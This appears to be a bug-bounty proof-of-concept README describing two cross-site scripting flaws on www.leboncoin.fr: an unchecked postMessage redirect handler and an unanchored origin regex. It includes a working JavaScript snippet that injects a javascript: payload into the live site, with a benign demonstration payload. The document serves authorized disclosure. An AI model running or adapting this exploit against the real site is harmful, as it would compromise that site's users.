# leboncoin.fr XSS proof-of-concept (findings F2 / F11)

Live bug-bounty proof for `*.leboncoin.fr` (authorized program scope).

**Open the page → click "Fire F2" → `www.leboncoin.fr` executes attacker JavaScript.**

- **F2 (Critical):** the partner-page `postMessage` handler assigns
  `window.location.href = e.data.redirect` with no `origin`, `source` or scheme check.
  Posting `{redirect:"javascript:…"}` from any website executes in the www origin.
  Document CSP is only `frame-ancestors` — no `script-src`.
- **F11 (Critical):** the GAM safeframe listener validates origins with an **unanchored**
  regex (`e.origin.match(/https:\/\/([a-z0-9])\w+.safeframe.googlesyndication.com/)`),
  so an origin like `https://xy.safeframe.googlesyndication.com.<attacker-domain>` passes
  and `window.open("javascript:…")` runs same-origin. That variant needs a domain + DV cert
  (not registered for this PoC); the handler's acceptance of the crafted origin string is
  proven in the report's CDP run.

Full write-up, evidence JSON and steps: see the engagement report (F2, F11).

Reproduction of F2 without this page:

```js
w = window.open("https://www.leboncoin.fr/partners/gift-card-apple");
// post every ~700ms until the listener registers; the payload paints the popup red,
// retitles it, confirms back to the opener, then alerts:
w.postMessage({redirect:"javascript:(function(){document.body.innerHTML='<h1 style=color:red>XSS on '+location.host+'</h1>';document.title='PWNED';window.opener.postMessage('PWNED','*');setTimeout(function(){alert('XSS on '+location.host)},150)})()"}, "*");
// your page: addEventListener("message", e => { if (e.data === "PWNED") /* XSS confirmed */ })
```
